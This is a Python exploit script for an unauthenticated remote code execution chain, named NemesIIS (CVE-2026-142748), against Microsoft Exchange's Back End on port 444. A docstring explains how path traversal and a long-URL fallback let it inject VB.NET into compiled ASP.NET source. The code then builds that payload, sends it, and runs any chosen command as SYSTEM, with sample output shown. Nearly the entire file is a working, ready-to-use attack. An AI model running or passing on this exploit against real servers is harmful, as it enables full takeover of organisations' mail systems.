#!/usr/bin/env python3
r"""NemesIIS (CVE-2026-142748) - unauthenticated RCE on the Exchange Back End (port 444).

Chain (no authentication, no config changes, no cookieless aspnet_filter):

  1. Request lands in the /PushNotifications application. It is anonymous and its
     web.config does not set `compilation defaultLanguage`, so pages compile as VB.NET.
     Its effective maxUrlLength is the default 260.
  2. `.../.../` traversal reaches ClientAccess\\Owa\\popout.aspx, a page with no
     `<%@ Page Language=... %>` directive, so it also compiles as VB.NET.
  3. The URL path is padded past 259 characters, which sends
     System.Web.Util.FileUtil.IsSuspiciousPhysicalPath down its "path too long"
     fallback. That fallback never checks `...`, and the legacy .NET path normalizer
     (Switch.System.IO.UseLegacyPathHandling=true, targetFramework < 4.6.2) resolves
     `...` to `..` when the file is opened, so the payload segment is popped and the
     real page is found. This is what makes the cookieless aspnet_filter gadget
     unnecessary on Exchange, where both sites clear that filter.
  4. The un-normalized physical path (with our payload segment) is emitted verbatim
     into the generated source as `#ExternalSource("<physical path>", line)`. The
     payload's first character is a typographic right quote, which VB accepts as a
     string delimiter, so it closes the filename literal, completes the directive,
     and injects a `Shared Sub New` (.cctor). The type initializer runs when ASP.NET
     instantiates the page, before the page is rendered.

Constraints:
  * Request.Path must not contain ':' (HttpRequest.ValidateInputIfRequiredByConfig),
    so the injected VB uses line separators instead of ':' to separate statements.
  * The payload must stay in one URL segment, so '/' cannot appear in it; the
    in-URL command form is limited to short commands without slashes.
  * Every request needs a unique virtual path, otherwise the compiled page (and its
    already-run .cctor) is reused and the command does not execute again.

Result on the lab box (Exchange SE RTM 15.2.2562.17, .NET 4.8.4380.0):
  $ python3 nemesiis-exchange-444.py --host <target> --cmd whoami
  nt authority\system

  $ python3 nemesiis-exchange-444.py --host <target> --header --cmd "cmd /c echo PWNED && whoami"
  PWNED
  nt authority\system
"""

import argparse
import http.client
import random
import ssl
import string
import urllib.parse

LS = "\u2028"   # LINE SEPARATOR: acts as a newline inside VB source
LQ = "\u201c"   # LEFT DOUBLE QUOTATION MARK: accepted as a VB string delimiter
RQ = "\u201d"   # RIGHT DOUBLE QUOTATION MARK

APP = "/PushNotifications/"
TAIL = "/.../.../Owa/popout.aspx"
HEADER = "X"


def build_payload(cmd=None):
    """Build the injected VB. If cmd is None the command comes from header X."""
    exec_src = (
        "HttpContext.Current.Request.Headers(" + LQ + HEADER + RQ + ")"
        if cmd is None
        else LQ + cmd + RQ
    )
    parts = [
        RQ + ",1)",                      # close #ExternalSource("...", N)
        "#If P=0",                       # swallow duplicate declarations
        "End Sub",
        "Shared Sub New",                # .cctor: runs when the page type is first used
        "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + exec_src + ")",
        "HttpContext.Current.Response.Write(o.StdOut.ReadAll())",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return LS.join(parts)


def build_path(payload, uniq_len):
    uniq = "".join(random.choice(string.ascii_letters) for _ in range(uniq_len))
    seg = uniq + payload
    return APP + urllib.parse.quote(seg, safe="") + TAIL, len(APP + seg + TAIL)


def send(host, port, path, header_cmd=None, timeout=30, proxy=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if proxy:
        # CONNECT through an HTTP proxy (e.g. a local MITM proxy on 127.0.0.1:8083);
        # the TLS session is still established with the target host.
        phost, pport = proxy.rsplit(":", 1)
        conn = http.client.HTTPSConnection(phost, int(pport), timeout=timeout, context=ctx)
        conn.set_tunnel(host, port)
    else:
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    headers = {"Host": "%s:%d" % (host, port), "User-Agent": "Mozilla/5.0", "Connection": "close"}
    if header_cmd is not None:
        headers[HEADER] = header_cmd
    conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
    for k, v in headers.items():
        conn.putheader(k, v)
    conn.endheaders()
    resp = conn.getresponse()
    body = resp.read().decode("utf-8", "replace")
    conn.close()
    return resp.status, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=444)
    ap.add_argument("--cmd", default="whoami", help="command to run")
    ap.add_argument("--header", action="store_true",
                    help="pass the command in header X (arbitrary commands, no slash limit)")
    ap.add_argument("--uniq-len", type=int, default=None,
                    help="length of the per-request random path prefix (auto if omitted)")
    ap.add_argument("--proxy", default=None, metavar="HOST:PORT",
                    help="send the request through this HTTP proxy (CONNECT tunnel)")
    args = ap.parse_args()

    payload = build_payload(None if args.header else args.cmd)
    # URL budget: len(APP) + segment + len(TAIL) <= 260 (maxUrlLength of the app)
    budget = 260 - len(APP) - len(TAIL)
    uniq_len = args.uniq_len
    if uniq_len is None:
        uniq_len = min(8, budget - len(payload))
    if uniq_len < 0 or len(payload) + uniq_len > budget:
        raise SystemExit("payload too long for the 260-char URL budget: %d" % len(payload))

    path, url_len = build_path(payload, uniq_len)
    # Sanity: the physical path must be long enough to hit the "too long" fallback.
    status, body = send(args.host, args.port, path,
                        header_cmd=args.cmd if args.header else None,
                        proxy=args.proxy)
    print("[*] url path length: %d" % url_len)
    print("[*] status: %d" % status)
    print(body)


if __name__ == "__main__":
    main()
